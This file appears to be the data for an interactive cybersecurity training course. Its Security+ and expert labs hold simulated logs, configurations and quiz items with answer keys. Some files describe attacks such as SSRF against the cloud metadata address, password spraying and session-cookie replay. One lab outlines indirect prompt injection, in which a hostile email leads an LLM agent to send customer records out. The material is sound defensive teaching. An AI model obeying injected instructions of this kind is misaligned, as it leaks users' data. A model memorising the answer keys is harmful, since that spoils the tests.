      "stix-feed.txt": "Indicator 1: domain = login-portal-verify.example\nIndicator 2: ipv4 = 203.0.113.199\nIndicator 3: sha256 = e3b0c44298fc1c149afbf4c8996fb924\nTTP: Credential harvesting via typosquatted OAuth consent page",
      "proxy.log": "11:12:04 10.8.1.14 GET docs.vendor.example 200\n11:15:39 10.8.1.27 POST login-portal-verify.example/oauth 200 user=mchen\n11:16:02 10.8.1.27 GET updates.os.example 200"
    },
    commands: {
      "ls": "proxy.log  stix-feed.txt"
    },
    quick: ["cat stix-feed.txt", "cat proxy.log", "grep login-portal-verify proxy.log"],
    steps: [
      {
        type: "input",
        prompt: "Hunt proxy.log against stix-feed.txt. Which internal user submitted a POST request to the malicious domain?",
        placeholder: "username",
        accept: ["mchen"],
        hint: "Run 'grep login-portal-verify proxy.log'.",
        why: "A POST to an OAuth phishing domain indicates credentials or tokens were likely submitted, requiring immediate session revocation."
      },
      {
        type: "choice",
        prompt: "Which protocol is paired with STIX to automate fetching and sharing structured threat feeds like stix-feed.txt?",
        o: ["TAXII", "SNMP", "Syslog", "LDAP"],
        a: 0,
        hint: "STIX is the structured format; the paired transport protocol starts with T.",
        why: "STIX/TAXII is the industry standard for automated cyber threat intelligence exchange across SOCs and ISACs."
      },
      {
        type: "choice",
        prompt: "On the Pyramid of Pain, why is detecting the attacker's TTP (malicious OAuth app consent) more durable than blocking Indicator 2 (203.0.113.199)?",
        o: ["Attackers can spin up a new IP in minutes, whereas changing their core TTPs is costly and slow", "IP addresses cannot be blocked in firewalls", "TTPs only apply to nation-states", "Blocking an IP automatically revokes OAuth tokens"],
        a: 0,
        hint: "Think about how easy it is for an attacker to swap an IP versus rebuilding their entire playbook.",
        why: "Behavioral detections and controls targeting TTPs (such as restricting user OAuth app consent) survive infrastructure rotation."
      }
    ]
  },
  {
    mod: "advcrypto",
    code: "PKI",
    track: "Advanced",
    title: "PKI Operations: SAN, Revocation & Cipher Hardening",
    role: "PKI / Crypto Engineer",
    mins: 14,
    scenario: "A private key for api-old.corp.local was accidentally exposed on a build runner, and an edge proxy still negotiates weak TLS 1.0 ciphers. Audit the PKI status and TLS config to fix both.",
    tools: ["cat", "grep"],
    files: {
      "tls-proxy.conf": "ssl_protocols TLSv1 TLSv1.1 TLSv1.2 TLSv1.3;\nssl_ciphers RC4-SHA:AES256-GCM-SHA384;\nssl_stapling off;",
      "cert-inventory.txt": "Cert 1: CN=api-old.corp.local | Serial: 44:9A:01 | Status: KEY_EXPOSED\nCert 2: CN=app.corp.local | SAN: app.corp.local, portal.corp.local | Status: VALID"
    },
    commands: {
      "ls": "cert-inventory.txt  tls-proxy.conf"
    },
    quick: ["cat tls-proxy.conf", "cat cert-inventory.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect tls-proxy.conf. Which protocol versions and cipher should be removed immediately?",
        o: ["Remove TLSv1, TLSv1.1, and RC4-SHA; keep only TLSv1.2 and TLSv1.3 with strong AEAD ciphers", "Remove TLSv1.3 and keep RC4-SHA for speed", "Disable TLSv1.2 and keep TLSv1 only", "Nothing needs changing because TLSv1.3 is listed"],
        a: 0,
        hint: "Legacy protocols and RC4 allow downgrade and cryptographic attacks.",
        why: "Disabling TLS 1.0/1.1 and broken ciphers like RC4 prevents downgrade attacks and meets PCI DSS and modern compliance baselines."
      },
      {
        type: "choice",
        prompt: "In cert-inventory.txt, Cert 1's private key was exposed. What must the CA do, and which setting in tls-proxy.conf speeds up revocation checks for clients?",
        o: ["Revoke Serial 44:9A:01 (CRL/OCSP) and enable ssl_stapling on (OCSP stapling)", "Wait for Cert 1 to expire naturally", "Add Cert 1 to the SAN field of Cert 2", "Delete the Root CA"],
        a: 0,
        hint: "Revocation invalidates compromised certificates before their Not After date.",
        why: "Immediate revocation plus OCSP stapling ensures browsers reject compromised certificates promptly without extra latency."
      },
      {
        type: "choice",
        prompt: "Where should high-value Issuing CA private keys be generated and stored in an enterprise PKI?",
        o: ["Inside a tamper-resistant Hardware Security Module (HSM)", "In a shared Git repository with Base64 encoding", "On a developer's laptop with chmod 644", "Inside a public DNS TXT record"],
        a: 0,
        hint: "Enterprise CA keys require dedicated hardware protection.",
        why: "HSMs keep private keys non-exportable in hardware, protecting the entire PKI trust chain."
      }
    ]
  },

  /* ===================== SECURITY+ SY0-701 TRACK (6) ===================== */
  {
    mod: "sec-concepts",
    code: "SC1",
    track: "Security+ SY0-701",
    title: "SY0-701 Lab: Zero Trust Planes, Controls & Change Management",
    role: "Security+ Architect",
    mins: 12,
    scenario: "Review a Zero Trust deployment diagram log and a Friday-evening change request to verify control-plane decisions, physical/deception safeguards, and CAB change compliance.",
    tools: ["cat", "grep"],
    files: {
      "zt-flow.txt": "Request: user=elena device=managed_ok posture=compliant -> resource=hr-db\n[Policy Engine] Evaluated policy ZT-14: ALLOW\n[Policy Administrator] Issued 15-min session token\n[Policy Enforcement Point] Opened TLS tunnel to hr-db",
      "change-req.txt": "CHG-904: Upgrade core firewall firmware\nCAB Approval: PENDING\nImpact Analysis: Complete\nBackout Plan: NONE (not needed)\nWindow: Friday 17:05 (peak payroll close)"
    },
    commands: {
      "ls": "change-req.txt  zt-flow.txt"
    },
    quick: ["cat zt-flow.txt", "cat change-req.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect zt-flow.txt. Which Zero Trust component operates in the Data Plane to open and enforce the session?",
        o: ["Policy Enforcement Point (PEP)", "Policy Engine (PE)", "Policy Administrator (PA)", "Change Advisory Board (CAB)"],
        a: 0,
        hint: "PE and PA are in the Control Plane; PEP sits in the Data Plane.",
        why: "SY0-701 tests the exact split between Control Plane (PE/PA) and Data Plane (PEP)."
      },
      {
        type: "choice",
        prompt: "Inspect change-req.txt. Why should the CAB reject CHG-904 right now?",
        o: ["It has no backout plan and is scheduled during peak payroll close without CAB approval", "Impact analysis is complete", "Firmware upgrades never need change management", "Friday changes are always illegal"],
        a: 0,
        hint: "Check the Backout Plan and Window lines.",
        why: "Every production change requires formal approval, a safe maintenance window, and a tested backout (rollback) plan."
      },
      {
        type: "choice",
        prompt: "A hospital places a legacy MRI machine (that cannot run endpoint AV) onto an isolated VLAN with strict firewall ACLs. What functional control type is the isolated VLAN?",
        o: ["Compensating control", "Deterrent control", "Corrective control", "Directive control"],
        a: 0,
        hint: "It substitutes for a primary control that cannot be installed on the legacy hardware.",
        why: "Compensating controls reduce risk using an alternative safeguard when the primary control is infeasible."
      }
    ]
  },
  {
    mod: "threats-vulns",
    code: "TV2",
    track: "Security+ SY0-701",
    title: "SY0-701 Lab: Vulnerability Prioritization & Attack Triage",
    role: "Vulnerability Management Analyst",
    mins: 14,
    scenario: "Your vulnerability scanner finished its weekly run. Triage three findings using CVSS, asset exposure, and scan validation to decide what to patch first and spot a false positive.",
    tools: ["cat", "grep"],
    files: {
      "vuln-scan.csv": "host,exposure,cve,cvss,installed_ver,fixed_ver,note\nweb-pub-01,internet,CVE-2026-1102,8.8,2.4.1,2.4.9,Active exploit in wild\nlab-test-04,isolated,CVE-2026-1102,8.8,2.4.1,2.4.9,Dummy test data only\napp-int-02,internal,CVE-2025-8810,9.1,1.9.4-patched,1.9.4,Backported distro patch verified",
      "web-attacks.log": "Attempt A: 1,500 accounts tested with single password 'Summer2026!'\nAttempt B: Server fetched 169.254.169.254/latest/meta-data/ from user-supplied URL parameter"
    },
    commands: {
      "ls": "vuln-scan.csv  web-attacks.log"
    },
    quick: ["cat vuln-scan.csv", "cat web-attacks.log"],
    steps: [
      {
        type: "input",
        prompt: "Inspect vuln-scan.csv. Which hostname should be patched FIRST?",
        placeholder: "hostname",
        accept: ["web-pub-01"],
        hint: "Compare internet exposure, active exploitation, and whether app-int-02 is actually vulnerable.",
        why: "web-pub-01 is internet-facing with an actively exploited flaw; app-int-02 already has a verified backported patch."
      },
      {
        type: "choice",
        prompt: "How should you classify the CVE-2025-8810 finding on app-int-02 after verifying the backported patch is installed?",
        o: ["False positive", "False negative", "Zero-day vulnerability", "Compensating control"],
        a: 0,
        hint: "The scanner reported a flaw that does not actually exist on that host.",
        why: "Uncredentialed banner checks often misflag backported distro patches as false positives; credentialed scans improve accuracy."
      },
      {
        type: "choice",
        prompt: "Inspect web-attacks.log. What are Attempt A and Attempt B respectively?",
        o: ["Password spraying and Server-Side Request Forgery (SSRF)", "Credential stuffing and CSRF", "Brute force and SQL injection", "Phishing and Clickjacking"],
        a: 0,
        hint: "One password across many accounts = spraying; server fetching internal metadata IP = SSRF.",
        why: "Distinguishing password spraying from credential stuffing and SSRF from CSRF is heavily tested on SY0-701."
      }
    ]
  },
  {
    mod: "sec-crypto",
    code: "CRY3",
    track: "Security+ SY0-701",
    title: "SY0-701 Lab: Password Storage, Salting & PKI Validation",
    role: "Security Systems Analyst",
    mins: 12,
    scenario: "Audit a user authentication table and a PKI certificate request (CSR) before a new customer portal launches.",
    tools: ["cat", "grep"],
    files: {
      "password-db.txt": "alice : sha256(password123) = ef92b778bafe771e...\nbob   : sha256(password123) = ef92b778bafe771e...\n# Notice: identical hashes for identical passwords, no salt, fast SHA-256",
      "portal.csr.txt": "Subject: CN=portal.acme.example\nRequested SANs: portal.acme.example, api.acme.example, pay.acme.example\nPublic Key: ECDSA P-256\nPrivate Key Location: Hardware TPM / HSM (not included in CSR)"
    },
    commands: {
      "ls": "password-db.txt  portal.csr.txt"
    },
    quick: ["cat password-db.txt", "cat portal.csr.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect password-db.txt. Why do alice and bob have identical hashes, and what fixes it?",
        o: ["No unique per-user salt was added; switch to unique salts with a slow key-stretching algorithm like Argon2id, bcrypt, or PBKDF2", "SHA-256 is a symmetric cipher", "Alice and Bob must share one encryption key", "Encode the passwords in Base64 first"],
        a: 0,
        hint: "Unique salts defeat rainbow tables and hide identical passwords; key stretching slows down GPU cracking.",
        why: "Salting plus key stretching is the foundational standard for secure password storage."
      },
      {
        type: "choice",
        prompt: "Inspect portal.csr.txt. Which certificate extension allows one certificate to secure portal, api, and pay subdomains at once?",
        o: ["Subject Alternative Name (SAN)", "Certificate Revocation List (CRL)", "Online Certificate Status Protocol (OCSP)", "Key Escrow"],
        a: 0,
        hint: "Look at the Requested SANs line in portal.csr.txt.",
        why: "SAN entries let a single TLS certificate cover multiple hostnames cleanly."
      },
      {
        type: "choice",
        prompt: "In portal.csr.txt, why is the private key NOT included in the CSR sent to the Certificate Authority?",
        o: ["A CSR only submits the public key and identity details; the private key must never leave the requester's secure storage", "The CA generates the client's password instead", "CSRs only contain symmetric AES keys", "Private keys are published inside the final certificate"],
        a: 0,
        hint: "Only the public key is embedded in a signed X.509 certificate.",
        why: "Keeping the private key local (ideally in an HSM or TPM) ensures nobody, not even the CA, can impersonate the server."
      }
    ]
  },
  {
    mod: "sec-arch",
    code: "AR4",
    track: "Security+ SY0-701",
    title: "SY0-701 Lab: Enterprise Network, IPsec & Backup Recovery",
    role: "Security Architect",
    mins: 15,
    scenario: "Audit a branch VPN tunnel config, a perimeter failure-mode setting, and a backup restore plan after a simulated Thursday outage.",
    tools: ["cat", "grep"],
    files: {
      "vpn-ipsec.conf": "tunnel: branch-nyc-to-hq\nmode: tunnel\nprotocol: ESP (AES-256-GCM)\nremote_users: split-tunnel enabled (only 10.0.0.0/8 routed via VPN)",
      "backup-schedule.txt": "Sunday 01:00    : Full Backup (verified)\nMonday 01:00    : Differential (all changes since Sunday)\nTuesday 01:00   : Differential (all changes since Sunday)\nWednesday 01:00 : Differential (all changes since Sunday)\nThursday 10:00  : Server disk failure!\nMedia Disposal  : Retiring 4 NVMe SSDs (team proposed degaussing)"
    },
    commands: {
      "ls": "backup-schedule.txt  vpn-ipsec.conf"
    },
    quick: ["cat vpn-ipsec.conf", "cat backup-schedule.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect vpn-ipsec.conf. Why is ESP chosen instead of AH for this site-to-site VPN?",
        o: ["ESP encrypts the payload (confidentiality) plus integrity/auth, while AH does not encrypt", "AH only works on Wi-Fi networks", "ESP disables tunnel mode", "AH cannot carry IPv4 traffic"],
        a: 0,
        hint: "AH = Authentication Header (no encryption); ESP = Encapsulating Security Payload (encrypted).",
        why: "Site-to-site VPNs over the public internet use IPsec ESP in Tunnel mode to encrypt the entire original IP packet."
      },
      {
        type: "choice",
        prompt: "Inspect backup-schedule.txt. To restore the server after Thursday's 10:00 failure, which backup sets are needed?",
        o: ["Sunday's Full backup plus Wednesday's Differential backup only (2 sets)", "Sunday's Full plus Monday, Tuesday, and Wednesday backups (4 sets)", "Wednesday's Differential backup alone (1 set)", "Monday's Differential backup alone"],
        a: 0,
        hint: "Differential backups always contain every change since the last Full backup.",
        why: "Differential backups restore faster than incremental backups because you only ever need the last Full plus the latest Differential."
      },
      {
        type: "choice",
        prompt: "Look at the Media Disposal note in backup-schedule.txt. Why will degaussing fail on the 4 retiring NVMe SSDs?",
        o: ["SSDs use flash memory rather than magnetic platters, so magnetic fields do not erase them; use cryptographic erasure or physical shredding", "Degaussing only works on 2.5-inch drives", "NVMe drives automatically re-download data from RAID", "Degaussing only erases the operating system partition"],
        a: 0,
        hint: "Degaussing works on magnetic HDDs and tapes, not solid-state NAND flash.",
        why: "Choosing the right sanitization method for SSDs vs. magnetic HDDs is a classic SY0-701 operational safeguard."
      }
    ]
  },
  {
    mod: "sec-ops",
    code: "OP5",
    track: "Security+ SY0-701",
    title: "SY0-701 Lab: NAC Quarantine, Email Auth & FIM Investigation",
    role: "Security Operations Engineer",
    mins: 15,
    scenario: "Three operational alerts landed in your queue: a contractor laptop plugged into an office switch, an email spoofing alert, and a File Integrity Monitoring (FIM) alert on a Linux web host.",
    tools: ["cat", "grep"],
    files: {
      "nac-event.log": "Port Gi1/0/14: 802.1X auth=OK | Posture Check: Antivirus=OUTDATED, OS_Patch=MISSING\nAction: Assigned VLAN 99 (Remediation/Quarantine)",
      "dns-email.txt": "corp.example TXT \"v=spf1 ip4:203.0.113.10 -all\"\n_dmarc.corp.example TXT \"v=DMARC1; p=reject; rua=mailto:dmarc@corp.example\"",
      "fim-alert.log": "CRITICAL: Hash mismatch on /etc/passwd on web03\nExpected SHA256: 4a1b9c...\nObserved SHA256: 8f3d2e...\nNetFlow Summary: web03 -> 198.51.100.44:443 (outbound 12.4 MB)"
    },
    commands: {
      "ls": "dns-email.txt  fim-alert.log  nac-event.log"
    },
    quick: ["cat nac-event.log", "cat dns-email.txt", "cat fim-alert.log"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect nac-event.log. Why was the contractor laptop placed on VLAN 99 even though 802.1X authentication succeeded?",
        o: ["NAC posture assessment detected outdated AV and missing OS patches, triggering dynamic quarantine VLAN assignment", "The switch port is broken", "VLAN 99 is the default production finance VLAN", "802.1X only works on wireless networks"],
        a: 0,
        hint: "NAC checks both identity and device health (posture).",
        why: "Dynamic VLAN quarantine isolates unhealthy endpoints until they patch and update, preventing malware from entering the corporate LAN."
      },
      {
        type: "choice",
        prompt: "Inspect dns-email.txt. What happens when an unauthorized external server sends an email spoofing @corp.example?",
        o: ["Receiving mail servers reject it because SPF uses hardfail (-all) and DMARC enforces p=reject", "It is delivered to spam with no action", "DMARC encrypts the email body", "SPF automatically blocks the sender's firewall"],
        a: 0,
        hint: "Notice both '-all' in SPF and 'p=reject' in DMARC.",
        why: "Combining SPF, DKIM, and DMARC p=reject stops direct domain spoofing at receiving mail gateways."
      },
      {
        type: "input",
        prompt: "Inspect fim-alert.log. Which critical Linux system file had an unexpected SHA-256 hash change on web03?",
        placeholder: "e.g. /etc/...",
        accept: ["/etc/passwd", "passwd"],
        hint: "Check the CRITICAL line in fim-alert.log.",
        why: "FIM alerts on core system files like /etc/passwd combined with unusual NetFlow outbound spikes indicate active host tampering."
      }
    ]
  },
  {
    mod: "sec-grc",
    code: "GC6",
    track: "Security+ SY0-701",
    title: "SY0-701 Lab: Quantitative Risk (ALE), BIA & Breach Notification",
    role: "GRC / Risk Analyst",
    mins: 12,
    scenario: "Leadership asked for a quantitative risk calculation on a payment database, a BIA metric summary, and the legal breach notification deadline for an EU customer incident.",
    tools: ["cat"],
    files: {
      "risk-calc.txt": "Asset: Payment Database Server\nAsset Value (AV): $500,000\nExposure Factor (EF): 30% (0.30)\nAnnualized Rate of Occurrence (ARO): 0.20 (once every 5 years)",
      "bia-metrics.txt": "Max tolerable data loss: 15 minutes\nTarget time to restore service: 2 hours\nIncident Scope: Personal data of 4,200 EU residents exposed at 09:00 UTC"
    },
    commands: {
      "ls": "bia-metrics.txt  risk-calc.txt"
    },
    quick: ["cat risk-calc.txt", "cat bia-metrics.txt"],
    steps: [
      {
        type: "input",
        prompt: "Using risk-calc.txt, calculate the Annualized Loss Expectancy (ALE = AV x EF x ARO) in dollars.",
        placeholder: "e.g. 30000",
        accept: ["30000", "$30000", "$30,000", "30,000"],
        hint: "SLE = $500,000 x 0.30 = $150,000. Now multiply SLE by ARO (0.20).",
        why: "ALE ($30,000/year) tells leadership the maximum annual budget that makes financial sense to spend mitigating that specific risk."
      },
      {
        type: "choice",
        prompt: "In bia-metrics.txt, '15 minutes max data loss' and '2 hours target restore time' correspond to which two BIA metrics?",
        o: ["RPO = 15 minutes, RTO = 2 hours", "RTO = 15 minutes, RPO = 2 hours", "MTBF = 15 minutes, MTTR = 2 hours", "SLE = 15 minutes, ARO = 2 hours"],
        a: 0,
        hint: "Recovery Point = data loss window; Recovery Time = downtime window.",
        why: "RPO dictates backup/replication frequency, while RTO dictates failover speed and disaster recovery site tier."
      },
      {
        type: "input",
        prompt: "Under GDPR, within how many hours must the company notify the EU supervisory authority after becoming aware of the personal data breach?",
        placeholder: "e.g. 72",
        accept: ["72", "72 hours", "72h"],
        hint: "GDPR Article 33 sets a strict 3-day window measured in hours.",
        why: "Missing GDPR's 72-hour notification deadline exposes organizations to heavy regulatory penalties."
      }
    ]
  },

  /* ===================== LEVEL 4: EXPERT (5) ===================== */
  {
    mod: "grc",
    code: "GRC",
    track: "Expert",
    title: "PCI DSS Scope Reduction & Audit Evidence Review",
    role: "GRC Lead",
    mins: 12,
    scenario: "A retail company faces 40 PCI DSS audit gaps across a flat network. Review the network map and vendor audit reports to reduce scope and verify third-party assurance.",
    tools: ["cat"],
    files: {
      "pci-scope.txt": "Current State: Flat 10.50.0.0/16 network (220 servers, 4 handle cardholder data)\nProposed State: Isolate the 4 payment servers in a firewalled CDE VLAN with strict ACLs + tokenization",
      "vendor-audits.txt": "Vendor A (Cloud Payroll): Provided SOC 2 Type I report (point-in-time design only)\nVendor B (Payment Gateway): Provided SOC 2 Type II (12-month operating effectiveness) + PCI AoC"
    },
    commands: {
      "ls": "pci-scope.txt  vendor-audits.txt"
    },
    quick: ["cat pci-scope.txt", "cat vendor-audits.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect pci-scope.txt. Why does isolating the 4 payment servers in a firewalled CDE VLAN dramatically cut audit effort?",
        o: ["Network segmentation removes the other 216 non-cardholder servers from PCI DSS scope", "Firewalls automatically pass PCI DSS without audits", "Tokenization removes the need for TLS", "Flat networks are exempt from PCI DSS"],
        a: 0,
        hint: "Any host on a flat network that can reach cardholder systems falls into PCI scope.",
        why: "Segmentation plus tokenization is the primary architectural strategy for shrinking compliance scope and cost."
      },
      {
        type: "choice",
        prompt: "Compare Vendor A and Vendor B in vendor-audits.txt. Why is Vendor B's audit assurance stronger?",
        o: ["SOC 2 Type II verifies controls operated effectively over 12 months, whereas Type I only checks design on a single day", "SOC 2 Type I is only for public websites", "Type I is always newer than Type II", "PCI AoC replaces all security controls"],
        a: 0,
        hint: "Type I = point-in-time design; Type II = sustained operating effectiveness.",
        why: "Enterprise vendor risk programs require SOC 2 Type II for critical processors handling sensitive customer data."
      },
      {
        type: "choice",
        prompt: "Which SOC report is safe to post publicly on a company's marketing trust center without an NDA?",
        o: ["SOC 3", "SOC 2 Type II", "SOC 1 Type II", "Raw vulnerability scan CSV"],
        a: 0,
        hint: "One SOC report is specifically written as a public general-use summary.",
        why: "SOC 2 reports contain sensitive internal control details shared under NDA; SOC 3 is the public-facing seal."
      }
    ]
  },
  {
    mod: "architecture",
    code: "ARC",
    track: "Expert",
    title: "Zero Trust & Microsegmentation Architecture Review",
    role: "Principal Security Architect",
    mins: 14,
    scenario: "Review a proposed microservices traffic policy where every pod can talk to every other pod inside the cluster. Design the least-privilege service-to-service controls.",
    tools: ["cat"],
    files: {
      "cluster-net.txt": "Namespace: prod\nPods: web-frontend, auth-api, billing-db\nCurrent NetworkPolicy: ALLOW ALL internal pod-to-pod traffic\nService Identity: Plain HTTP inside cluster, shared static API key",
      "proposal.txt": "Option 1: Enforce mTLS (mutual TLS) with short-lived SPIFFE identities + default-deny NetworkPolicy\nOption 2: Add a larger perimeter firewall at the internet edge only"
    },
    commands: {
      "ls": "cluster-net.txt  proposal.txt"
    },
    quick: ["cat cluster-net.txt", "cat proposal.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect cluster-net.txt. What happens if web-frontend is compromised under the current ALLOW ALL policy?",
        o: ["The attacker can connect directly to billing-db over plaintext and reuse the shared static API key", "The perimeter firewall blocks pod-to-pod traffic automatically", "Kubernetes isolates pods by default", "Plain HTTP prevents lateral movement"],
        a: 0,
        hint: "Perimeter firewalls never see east-west traffic inside the cluster.",
        why: "Zero Trust assumes the internal network is hostile; east-west microsegmentation stops lateral movement."
      },
      {
        type: "choice",
        prompt: "In proposal.txt, why is Option 1 (mTLS + default-deny NetworkPolicy) the right Zero Trust fix?",
        o: ["Every service cryptographically proves its identity on both ends and only explicitly allowed paths (web -> auth -> billing-db) can connect", "mTLS removes the need for logging", "Default-deny blocks all internet users", "SPIFFE disables encryption to improve latency"],
        a: 0,
        hint: "Mutual TLS authenticates both client and server workloads.",
        why: "Combining default-deny microsegmentation with short-lived mTLS identities enforces Zero Trust inside modern cloud clusters."
      },
      {
        type: "choice",
        prompt: "Which security principle does replacing a shared static API key with short-lived workload certificates enforce?",
        o: ["Eliminating long-lived shared secrets and limiting blast radius", "Security through obscurity", "Risk transference", "Fail-open availability"],
        a: 0,
        hint: "Short-lived, per-workload credentials expire quickly and are tied to one service.",
        why: "Short-lived cryptographic workload identities eliminate manual key rotation and static credential sprawl."
      }
    ]
  },
  {
    mod: "revexploit",
    code: "RE",
    track: "Expert",
    title: "Binary Hardening Audit: ASLR, NX, PIE & Memory Safety",
    role: "Product Security Engineer",
    mins: 14,
    scenario: "A C++ network daemon is preparing for production release. Inspect its compiler hardening flags and static analysis output to ensure modern OS memory protections are enabled.",
    tools: ["cat", "checksec"],
    files: {
      "sast-report.txt": "File: parser.c line 84\nFinding: Unsafe unbounded copy into 64-byte stack buffer\nFinding: Signed/unsigned length check before allocation (potential integer overflow)",
      "build-flags.txt": "Target: ingest-daemon\nCompiler flags: -O2 -fno-stack-protector -z execstack -no-pie"
    },
    commands: {
      "ls": "build-flags.txt  sast-report.txt",
      "checksec": "RELRO:    No RELRO\nCANARY:   No canary found\nNX:       NX disabled (stack executable)\nPIE:      No PIE (fixed base address)"
    },
    quick: ["checksec", "cat build-flags.txt", "cat sast-report.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Run 'checksec'. Why is 'NX disabled (stack executable)' a critical hardening failure?",
        o: ["It allows memory regions meant for data (the stack) to be executed as code if memory corruption occurs", "It disables TLS encryption on sockets", "It prevents the daemon from reading config files", "It slows down CPU caching"],
        a: 0,
        hint: "NX (Non-Executable / DEP) enforces Write-XOR-Execute on memory pages.",
        why: "Keeping NX enabled prevents data buffers from executing as machine instructions."
      },
      {
        type: "choice",
        prompt: "Which two compiler flags fix the missing stack canary and missing PIE randomization shown in checksec?",
        o: ["Enable -fstack-protector-strong and -fPIE -pie (removing -fno-stack-protector, -z execstack, and -no-pie)", "Add -O0 to turn off optimizations", "Compile as static root setuid binary", "Strip debug symbols only"],
        a: 0,
        hint: "Stack canaries detect stack buffer overwrites; PIE lets ASLR randomize the binary's base address.",
        why: "Modern production builds enforce Full RELRO, stack canaries, NX, and PIE/ASLR as defense-in-depth."
      },
      {
        type: "choice",
        prompt: "Inspect sast-report.txt. What is the root-cause engineering fix for parser.c line 84?",
        o: ["Enforce strict bounds checking on buffer sizes and validate unsigned lengths before allocation (or migrate parsers to memory-safe languages like Rust)", "Hide the binary name in ps output", "Disable SAST warnings in CI", "Increase the buffer from 64 bytes to 128 bytes without bounds checks"],
        a: 0,
        hint: "Bigger buffers without bounds checks still overflow.",
        why: "Bounds validation (or memory-safe languages) eliminates the underlying memory-safety defect rather than merely raising the bar."
      }
    ]
  },
  {
    mod: "emerging",
    code: "EMG",
    track: "Expert",
    title: "AI Security & Supply-Chain SBOM Verification",
    role: "Emerging Tech Security Engineer",
    mins: 12,
    scenario: "Your team is shipping an internal LLM support assistant and a containerized microservice. Audit the prompt-handling design and the container's SBOM/attestation status before launch.",
    tools: ["cat"],
    files: {
      "llm-arch.txt": "Flow: User Email -> Concatenated directly into System Prompt -> LLM with direct write_database() and send_email() tool access (no approval gate)\nRisk: Untrusted external email text can contain hidden instructions",
      "sbom-check.txt": "Image: payments-api:v4.2\nSBOM: CycloneDX generated\nCosign Signature: VERIFIED\nDependency Alert: lib-xml-parse 1.2.0 -> CVE-2026-4410 (Critical, fix in 1.2.4)"
    },
    commands: {
      "ls": "llm-arch.txt  sbom-check.txt"
    },
    quick: ["cat llm-arch.txt", "cat sbom-check.txt"],
    steps: [
      {
        type: "choice",
        prompt: "Inspect llm-arch.txt. What AI-specific attack occurs if an external email contains hidden instructions telling the assistant to email customer records to an attacker?",
        o: ["Indirect prompt injection", "ARP poisoning", "DNS amplification", "Bluejacking"],
        a: 0,
        hint: "Untrusted third-party data (an email) hijacks the model's tool execution.",
        why: "Defend LLM agents with strict least-privilege tools, human confirmation gates on sensitive actions, and separation of untrusted data from instructions."
      },
      {
        type: "input",
        prompt: "Inspect sbom-check.txt. Which vulnerable package name needs to be upgraded to version 1.2.4 before deploying payments-api:v4.2?",
        placeholder: "package name",
        accept: ["lib-xml-parse"],
        hint: "Check the Dependency Alert line in sbom-check.txt.",
        why: "An SBOM (Software Bill of Materials) lets security teams pinpoint vulnerable transitive dependencies in seconds."
      },
      {
        type: "choice",
        prompt: "In sbom-check.txt, Cosign Signature is VERIFIED, yet CVE-2026-4410 is still present. What does a valid image signature actually prove?",
        o: ["It proves build provenance and integrity (the image was built by your pipeline and not tampered with), not that its dependencies are free of CVEs", "It guarantees zero vulnerabilities inside the container", "It automatically patches libraries at runtime", "It encrypts the container's network traffic"],
        a: 0,
        hint: "Signing verifies who built the artifact; vulnerability scanning checks what is inside it.",
        why: "Supply-chain security requires BOTH cryptographic signing (provenance) and continuous SBOM vulnerability scanning."
      }
    ]
  },
  {
    mod: "career",
    code: "CAR",
    track: "Expert",
    title: "Interview & Job-Readiness Incident Walkthrough",
    role: "Hiring Manager Simulation",
    mins: 12,
    scenario: "Final job-readiness check: you are in a live technical interview for a Junior SOC / Security Engineer role. Review the live alert packet and deliver a structured, calm, executive-ready triage response.",
    tools: ["cat"],
    files: {
      "interview-alert.txt": "Alert: Impossible Travel + Unusual Cloud S3 Download\nUser: r.patel (Finance Manager)\n08:10 EST: Login from New York (managed corporate laptop, MFA OK)\n08:19 EST: Login from Eastern Europe (unmanaged device, session cookie replayed)\n08:21 EST: Bulk download of 140 files from s3://corp-tax-docs/",
      "rubric.txt": "Hiring Managers look for:\n1. Immediate containment (stop active loss first)\n2. Root cause hypothesis (how did the attacker bypass MFA?)\n3. Clear communication & long-term prevention"
    },
    commands: {
      "ls": "interview-alert.txt  rubric.txt"
    },
    quick: ["cat interview-alert.txt", "cat rubric.txt"],
    steps: [
      {
        type: "choice",
        prompt: "In interview-alert.txt, how did the attacker access the account from an unmanaged device without completing a new MFA prompt?",
        o: ["Session cookie theft / replay (adversary-in-the-middle phishing or infostealer malware on the endpoint)", "Brute-forcing AES-256 in 9 minutes", "SQL injection on S3", "Changing the DNS TTL"],
        a: 0,
        hint: "Look at the 08:19 EST line: 'session cookie replayed'.",
        why: "Session hijacking bypasses MFA after login; explaining this clearly in interviews immediately signals real-world SOC maturity."
      },
      {
        type: "choice",
        prompt: "What is your FIRST containment action in the next 60 seconds?",
        o: ["Revoke all active SSO/cloud session tokens for r.patel, reset credentials, and isolate r.patel's laptop via EDR to check for infostealers", "Wait for r.patel to reply to an email tomorrow", "Delete the S3 bucket immediately", "Rewrite the company's Acceptable Use Policy"],
        a: 0,
        hint: "Password reset alone does NOT always kill an already-active stolen session cookie; you must revoke active tokens.",
        why: "Revoking active refresh/session tokens immediately cuts off the replayed cookie while EDR containment protects the endpoint."
      },
      {
        type: "choice",
        prompt: "When the interviewer asks how to prevent this class of attack long-term, what is the strongest architectural answer?",
        o: ["Require FIDO2 phishing-resistant MFA, enforce device-bound conditional access (managed devices only), and enable S3 anomaly/DLP alerts", "Ask employees to memorize longer passwords", "Disable S3 access logging to reduce noise", "Allow unmanaged personal devices on the VPN"],
        a: 0,
        hint: "Combine phishing-resistant auth + device trust + egress detection.",
        why: "Pairing phishing-resistant FIDO2 with managed-device conditional access blocks unmanaged session replay even if a user is phished."
      }
    ]
  }
];
